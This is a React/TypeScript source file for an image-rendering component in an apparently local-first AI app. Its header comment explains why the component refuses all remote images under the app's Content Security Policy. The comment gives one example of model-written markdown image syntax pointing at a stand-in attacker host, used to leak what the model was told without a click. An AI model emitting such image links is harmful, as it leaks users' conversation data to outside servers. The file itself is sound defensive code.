// Copyright (c) 2024-2026 Jesse Morgan
// SPDX-License-Identifier: AGPL-3.0-or-later

import React, { useCallback, useMemo } from 'react';
import type { ImageBlockProps } from '../types';

// ---------------------------------------------------------------------------
// A PERMIT BRANCH NAMES A POLICY THAT EXISTS — FINISH.md P0-248.
//
// WHAT WAS WRONG. This file used to block `http://` with a visible "Image
// blocked for security" and let `https://` through a branch that believed it
// was permitted. It was not. The shipped production policy, extracted by
// calling `buildCspPolicy(false, [])` rather than reading it off the source,
// is byte-for-byte:
//
//   img-src 'self' app: data: blob:
//
// There is no `https:` in it and there never was. Driven against real Chromium
// under that exact header, BOTH schemes are refused before the request leaves
// the browser:
//
//   Loading the image 'https://example.com/x.png' violates the following
//   Content Security Policy directive: "img-src 'self' app: data: blob:".
//   The action has been blocked.
//
// ...with `naturalWidth` 0 and no `onerror` a component can usefully tell
// apart from a 404. So the two outcomes were a refusal naming a policy that
// does not exist, and a silent broken icon. Same shape as P0-241 and P3-403,
// one layer out: the code was internally coherent and the browser was never
// asked.
//
// THE DECISION, AND IT IS A DECISION. Remote images are refused, in both
// schemes, on purpose — the component changes, not the policy. Widening
// `img-src` to `https:` was considered and rejected for three reasons:
//
//   1. Markdown here is model-generated or model-relayed text. `![](https://
//      attacker/?q=<whatever the model was just told>)` is an exfiltration
//      channel that needs no script and no click, and `img-src` is the control
//      that closes it. A local-first product that beacons on render is not
//      local-first.
//   2. `shell-security-controls.test.ts` asserts that the policy "never
//      permits a remote origin by default". That assertion is correct, P3-403
//      deliberately left it standing, and this row is not a reason to spend it.
//   3. The product's OWN images do not need it. `authenticated-image.tsx`
//      fetches bytes with the user's bearer token and renders an object URL;
//      `blob:` is already permitted. Nothing RigRun renders itself is remote.
//
// WHAT "HONEST" MEANS HERE. Every refusal is visible, states the reason in the
// user's own terms, and keeps the alt text — which for a model-written image is
// usually the only description of what was meant to be there. No refusal tells
// the user to go and do something in another application.
// ---------------------------------------------------------------------------

/** Maximum size for data: URIs (500 KB encoded). */
const MAX_DATA_URI_LENGTH = 500 * 1024;

/** Why an image is not being rendered. */
export type ImageRefusalReason =
  | 'empty'
  | 'remote'
  | 'oversize-data-uri'
  | 'non-image-data-uri'
  | 'unsupported-scheme';

export type ImageSrcDecision =
  | { permitted: true; src: string }
  | { permitted: false; reason: ImageRefusalReason; detail: string };

/**
 * The schemes this component permits, as a value rather than as control flow.
 *
 * It is exported because the cross-layer test asserts it against the real
 * `img-src` from `buildCspPolicy`. Two layers agreeing by coincidence is what
 * P0-248 was; this is them agreeing by construction.
 */
export const PERMITTED_IMAGE_SCHEMES = ['data:', 'blob:'] as const;

/**
 * The schemes this component refuses although markdown can express them. Also
 * asserted against the real policy — a scheme listed here must be ABSENT from
 * `img-src`, or this file is refusing something the browser would have allowed.
 */
export const REFUSED_IMAGE_SCHEMES = ['http:', 'https:'] as const;

/**
 * Describe a refusal in one sentence a user can act on, or correctly not act
 * on. `src` is echoed only as a hostname for the remote case: reproducing a
 * model-supplied URL verbatim in the UI invites clicking it.
 */
export function describeImageRefusal(reason: ImageRefusalReason, src: string): string {
  switch (reason) {
    case 'remote': {
      let host = '';
      try {
        host = new URL(src).hostname;
      } catch {
        host = '';
      }
      return host
        ? `RigRun does not load images from the internet, so ${host} was not contacted.`
        : 'RigRun does not load images from the internet.';
    }
    case 'oversize-data-uri':
      return 'This embedded image is larger than the 500 KB limit for inline images.';
    case 'non-image-data-uri':
      return 'This embedded attachment is not an image.';
    case 'unsupported-scheme':
      return 'This image address uses an address type RigRun cannot open.';
    case 'empty':
    default:
      return 'This image has no address.';
  }
}

/**
 * Decide whether an image src may be rendered.
 *
 * `http:` and `https:` land in the SAME branch, with the same reason. That is
 * the row: the two schemes had different outcomes for no reason the policy
 * could justify.
 */
export function validateImageSrc(src: string): ImageSrcDecision {
  if (!src || !src.trim()) {
    return { permitted: false, reason: 'empty', detail: '' };
  }

  if (src.startsWith('blob:')) return { permitted: true, src };

  if (src.startsWith('data:')) {
    if (src.length > MAX_DATA_URI_LENGTH) {
      return { permitted: false, reason: 'oversize-data-uri', detail: '' };
    }
    if (!src.startsWith('data:image/')) {
      return { permitted: false, reason: 'non-image-data-uri', detail: '' };
    }
    return { permitted: true, src };
  }

  if (src.startsWith('http://') || src.startsWith('https://')) {
    // Not "insecure http" and not "external https". `img-src` has no remote
    // origin of any scheme, so the browser refuses both identically and this
    // component says so identically.
    return { permitted: false, reason: 'remote', detail: src };
  }

  return { permitted: false, reason: 'unsupported-scheme', detail: src };
}

/**
 * Image component with lazy loading and lightbox trigger on click.
 * Renders images with proper alt text for accessibility.
 */
export const ImageBlock: React.FC<ImageBlockProps> = ({
  src,
  alt = '',
  title,
  onClick,
}) => {
  const decision = useMemo(() => validateImageSrc(src), [src]);
  const validatedSrc = decision.permitted ? decision.src : null;

  const handleClick = useCallback(() => {
    if (validatedSrc) {
      onClick?.(validatedSrc, alt);
    }
  }, [validatedSrc, alt, onClick]);

  const handleKeyDown = useCallback(
    (e: React.KeyboardEvent) => {
      if (e.key === 'Enter' || e.key === ' ') {
        e.preventDefault();
        if (validatedSrc) {
          onClick?.(validatedSrc, alt);
        }
      }
    },
    [validatedSrc, alt, onClick]
  );

  if (!decision.permitted) {
    // Visible, and specific. The old placeholder said "Image blocked for
    // security" for one scheme and rendered a silent broken icon for the other.
    const explanation = describeImageRefusal(decision.reason, decision.detail);
    return (
      <span
        className="rigrun-image-block rigrun-image-blocked"
        data-refusal={decision.reason}
        role="note"
        style={{
          display: 'block',
          margin: '16px 0',
          textAlign: 'center',
          padding: '12px',
          color: '#8A8478',
          fontSize: '13px',
          fontStyle: 'italic',
        }}
      >
        Image not shown — {explanation}
        {alt ? <span style={{ display: 'block', marginTop: 4 }}>{alt}</span> : null}
      </span>
    );
  }

  const isClickable = !!onClick;

  return (
    <span
      className="rigrun-image-block"
      style={{
        display: 'block',
        margin: '16px 0',
        textAlign: 'center',
      }}
    >
      <img
        src={validatedSrc ?? undefined}
        alt={alt}
        title={title}
        loading="lazy"
        decoding="async"
        onClick={isClickable ? handleClick : undefined}
        onKeyDown={isClickable ? handleKeyDown : undefined}
        role={isClickable ? 'button' : undefined}
        tabIndex={isClickable ? 0 : undefined}
        aria-label={isClickable ? `View ${alt || 'image'} full size` : undefined}
        style={{
          maxWidth: '100%',
          height: 'auto',
          borderRadius: '8px',
          cursor: isClickable ? 'zoom-in' : 'default',
          transition: 'opacity 0.2s',
        }}
      />
      {title && (
        <span
          style={{
            display: 'block',
            marginTop: '8px',
            fontSize: '13px',
            color: '#8BADB0',
            fontStyle: 'italic',
          }}
        >
          {title}
        </span>
      )}
    </span>
  );
};

export default ImageBlock;
